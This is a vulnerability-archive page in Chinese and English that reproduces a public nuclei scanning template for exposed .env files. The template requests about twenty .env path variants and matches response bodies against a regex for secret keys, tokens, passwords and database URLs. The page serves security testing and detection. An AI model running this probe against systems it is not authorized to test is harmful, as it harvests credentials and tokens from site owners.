---
title: 'generic-env: Generic Env File Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: generic-env
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-env.yaml
biupoc_url: https://poc.biu.life/ti/tE2cez5YOExIepWUgz9tb6gYBgiNCam2CGuIEXEmX8Frd-_7m63ZDqTMFdWciamo9HKj4oOS3Gc7F_Y
references:
- https://pentest-tools.com/vulnerabilities-exploits/generic-env-file-disclosure_28978
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-env.yaml
- https://beaglesecurity.com/blog/vulnerability/env-file-disclosure.html
- https://s4e.io/tools/env-file-disclosure-vulnerability-scanner
- https://nvd.nist.gov/vuln/detail/cve-2024-47056
- https://support.alertlogic.com/hc/en-us/articles/360035433651-Publicly-Accessible-env-File-Information-Disclosure
- https://www.acunetix.com/vulnerabilities/web/dotenv-env-file/
- https://unit42.paloaltonetworks.com/large-scale-cloud-extortion-operation/
---

# generic-env: Generic Env File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tE2cez5YOExIepWUgz9tb6gYBgiNCam2CGuIEXEmX8Frd-_7m63ZDqTMFdWciamo9HKj4oOS3Gc7F_Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：generic-env
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A .env file was discovered containing sensitive information like database credentials and tokens. It should not be publicly accessible.

## PoC

```yaml
id: generic-env

info:
  name: Generic Env File Disclosure
  author: kazet
  severity: high
  description: |
    A .env file was discovered containing sensitive information like database credentials and tokens. It should not be publicly accessible.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-552
  metadata:
    max-request: 22
  tags: config,exposure,env,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"
    payloads:
      paths:
        - "/.env"
        - "/.env.bak"
        - "/.env.dev"
        - "/.env.dev.local"
        - "/.env.development.local"
        - "/.env.prod"
        - "/.env.prod.local"
        - "/.env.production"
        - "/.env.production.local"
        - "/.env.local"
        - "/.env.stage"
        - "/.env.live"
        - "/.env.backup"
        - "/.env.save"
        - "/.env.old"
        - "/.env.www"
        - "/.env_1"
        - "/.env_sample"
        - "/.env.{{DN}}"
        - "/.env.{{SD}}"
        - "/api/.env"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "(?mi)^[a-z_]*(KEY|TOKEN|PASS|SECRET|DB_URL|DATABASE_URL|MAILER_URL)[a-z_]*="

      - type: word
        part: body
        negative: true
        words:
          - "<html"
# digest: 4a0a00473045022051b734acbb32375ed4c37fd2a32ae75d6f7d9665e5c2e40bdc496ec1dcde80dc022100e78885ff5ba53aca7acd8ce095f6aedd065fa7c62eb823d8b2adae36b28746fe:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_generic-env-generic-env-file-disclosure.yaml`](../../pocs/2025/2025_generic-env-generic-env-file-disclosure.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/generic-env-file-disclosure_28978
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-env.yaml
- https://beaglesecurity.com/blog/vulnerability/env-file-disclosure.html
- https://s4e.io/tools/env-file-disclosure-vulnerability-scanner
- https://nvd.nist.gov/vuln/detail/cve-2024-47056
- https://support.alertlogic.com/hc/en-us/articles/360035433651-Publicly-Accessible-env-File-Information-Disclosure
- https://www.acunetix.com/vulnerabilities/web/dotenv-env-file/
- https://unit42.paloaltonetworks.com/large-scale-cloud-extortion-operation/
